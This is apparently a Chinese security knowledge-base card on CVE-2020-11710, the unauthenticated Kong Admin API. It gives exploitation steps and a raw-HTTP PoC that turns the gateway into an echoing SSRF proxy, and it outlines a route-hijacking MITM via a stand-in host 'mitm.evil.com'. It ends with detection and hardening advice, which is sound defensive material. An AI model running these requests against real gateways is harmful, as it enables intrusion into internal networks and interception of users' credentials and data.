---
id: web-generic-ssrf-kong-admin-api-unauth-service-route-proxy
title: Kong Admin API 未授权访问（CVE-2020-11710）：添加 Service/Route 把网关变成可回显 SSRF，并可改写上游实现流量劫持
type: scenario
domain: web
path: web/generic/ssrf
technique: kong-admin-api-unauth-service-route-ssrf
tags:
- ssrf
- api-gateway
- kong
- unauthorized
- misconfiguration
- mitm
- cloud
cve:
- CVE-2020-11710
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: Kong Gateway Community <= 2.0.2（官方 Docker 默认配置；企业版不受影响）
verification:
  verified_by: V1191
  verified_at: '2026-12-13T21:54:15+08:00'
  notes: 已对照原文与唯一截图核对：社区版<=2.0.2 官方 Docker 默认 KONG_ADMIN_LISTEN=0.0.0.0 与 -p 8001:8001 映射、修复 commit 改 127.0.0.1、Service/Route 配置经 8000/site1 回显内网 WebGoat 页面（相对 CSS 未加载）均一致；MITM 为原文原理推演无实测，卡内已注明；affected_versions 按原文社区版<=2.0.2 且注明企业版不受影响；无赛事名与 source 字段；dedup 0 duplicate
url: /docs/web/generic/ssrf/web-generic-ssrf-kong-admin-api-unauth-service-route-proxy/
draft: false
kb_aliases:
- Kong 未授权访问
- Kong Admin API 8001
- CVE-2020-11710
- Kong 可回显 SSRF
- Kong 流量劫持 MITM
- API 网关管理面暴露
---

## 一句话结论

Kong Gateway 社区版 ≤2.0.2 的官方 Docker 安装示例把 Admin RESTful API（HTTP 8001 / HTTPS 8444）监听在 `0.0.0.0` 并通过 `-p 8001:8001`、`-p 8444:8444` 映射到宿主机，攻击者无需认证即可调用 Admin API 创建/修改 Service 与 Route，把 Kong 的上游指向任意内网地址：经 Proxy 端口 8000 访问即可让 Kong 代为请求内网服务并回显响应，形成可回显 SSRF；进一步可复制 Route、把原 Route 的上游改到攻击者中间人站点再转发回副本 Route，劫持南北向流量。修复方式是把 Admin 监听改为 `127.0.0.1`。

## 原理

- **组件分工**：Kong 的 Admin RESTful API（默认 8001/8444）负责管理配置——Service（上游地址）、Route（路径/域名匹配）、Upstream、Plugin；Proxy 端口（8000/8443）面向业务流量。Admin API 本身不带认证，设计上应只允许管理员访问。
- **漏洞根因是配置**：修复前官方 Docker 示例使用 `KONG_ADMIN_LISTEN=0.0.0.0:8001, 0.0.0.0:8444 ssl` 并映射 `-p 8001:8001 -p 8444:8444`，容器内 Admin API 监听全部地址且宿主机端口对公网开放；CVE-2020-11710 的修复 commit 就是把 Admin 端口监听从 `0.0.0.0` 改为 `127.0.0.1`。因此“任意版本 + 不当配置”都可能暴露，社区版 ≤2.0.2 的默认安装即受影响，企业版有 RBAC/鉴权不受影响。
- **为什么能变成 SSRF**：Admin API 允许创建 Service（`url` 字段即上游地址）与 Route（`paths`/`hosts` 匹配规则）。把 Service 的 `url` 设为内网地址、Route 设为任意路径后，访问 Proxy 端口的该路径，Kong 会向该内网地址发起请求并把响应原样返回——响应可回显，等于一个可配置、可回显的 SSRF 代理。
- **为什么危害放大**：Kong 是南北向流量入口，内网可达范围大，且常部署在云环境；SSRF 可进一步访问云厂商元数据/管理 API。Admin API 还能读取当前全部配置（Service 地址等），并通过修改上游实现 MITM：① 复制原 Route 得到副本（两者指向同一 Service，验证副本响应一致）；② 搭建中间人站点 `mitm.evil.com`，对请求/响应做保存、修改或丢弃后转发到副本 Route；③ 最后把原 Route 的上游改为 `mitm.evil.com`。此后普通用户的请求/响应都经过中间人，可窃取凭据与数据。
- **MITM 的可检测特征**：被劫持 Service 原本会收到来自不同源 IP 的请求，劫持后只收到来自中间人站点的请求；Kong 主机出现主动外连中间人域名的流量。

## 触发条件

- Kong Gateway 社区版使用默认/不当配置，Admin API 的 8001 或 8444 可从攻击者所在网络直接访问（未绑定 127.0.0.1、未加 ACL）。
- Admin API 未启用认证类插件/企业版 RBAC；Proxy 端口（8000/8443）可达。
- 目标内网存在攻击者想访问的服务，或需读取 Kong 自身配置。
- MITM 变体还要求能创建 Service/Route 并把上游改为外部可控站点（出网可达）。

## 利用步骤

1. 探测 Admin API：请求 `http://target:8001/`（或 8444）返回 Kong 版本/配置信息即未授权；`GET /services`、`GET /routes` 可读取现有配置。
2. 创建指向内网的 Service：`POST /services`，JSON 体中 `url` 设为内网目标（如 `http://10.x.x.x:8080`）。
3. 为该 Service 创建 Route：`POST /services/<name>/routes`，`paths` 设为任意路径（如 `/site1`）。
4. 访问 Proxy：`http://target:8000/site1`，Kong 转发到内网服务并回显响应；页面内相对路径的静态资源需再建 Service/Route 映射对应路径。
5. 需要读取配置或扩大范围时，继续用 Admin API 列出/新增 Service、Route、Plugin。
6. MITM 变体：复制原 Route → 建中间人站点并转发到副本 → 把原 Route 上游改为中间人站点（按上文原理顺序执行，最后一步改上游以避免业务中断）。

## PoC

```http
GET http://target:8001/ HTTP/1.1
Host: target

POST http://target:8001/services HTTP/1.1
Host: target
Content-Type: application/json

{"name":"ssrf","url":"http://10.0.0.5:8080"}

POST http://target:8001/services/ssrf/routes HTTP/1.1
Host: target
Content-Type: application/json

{"paths":["/site1"]}
```

```text
访问 http://target:8000/site1 → 返回内网 10.0.0.5:8080 的页面内容（可回显 SSRF）
```

说明：Admin API 路径与字段随 Kong 版本略有差异；MITM 部分原文仅给出原理推演，未给出实测截图。

## 变体与关联

- **云环境放大**：SSRF 指向云厂商元数据/管理 API 可获取实例凭据，与云元数据类 SSRF 手法衔接；Kong 常部署在云上，管理面暴露时优先级更高。
- **流量劫持（MITM）**：复制 Route + 改上游指向中间人 + 中间人转发回副本 Route，可对经过网关的 HTTP/HTTPS 流量做记录、篡改或丢弃；检测特征是上游服务只见中间人来源、Kong 主机主动外连中间人域名。
- **同类组件**：其它 API 网关/管理面（APISIX、Higress、各类控制台）暴露管理端口且无认证时，同样可“配置即 SSRF/流量劫持”；审计时优先找 8001/9000/管理端口的未授权访问。
- **不是版本专属**：CVE 修复的是默认配置，任何版本只要 Admin API 可从不可信网络访问且无鉴权都存在同等风险。

## 检测与防御

- **检测**：8001/8444 端口对外暴露；Admin API 出现新建/修改 Service、Route 的请求且来源异常；Kong 主机主动连接外部域名（MITM 特征）；上游服务请求来源集中为单一 IP/域名；配置中出现指向内网或外部可疑域名的 `url`。
- **防御**：`KONG_ADMIN_LISTEN=127.0.0.1:8001`，Docker 映射写成 `127.0.0.1:8001:8001`/`127.0.0.1:8444:8444`；管理面加认证与 ACL（企业版 RBAC、前置网关/网络策略）；管理面与业务面网络隔离，仅运维网段可达；监控 Admin API 变更审计与出站流量。
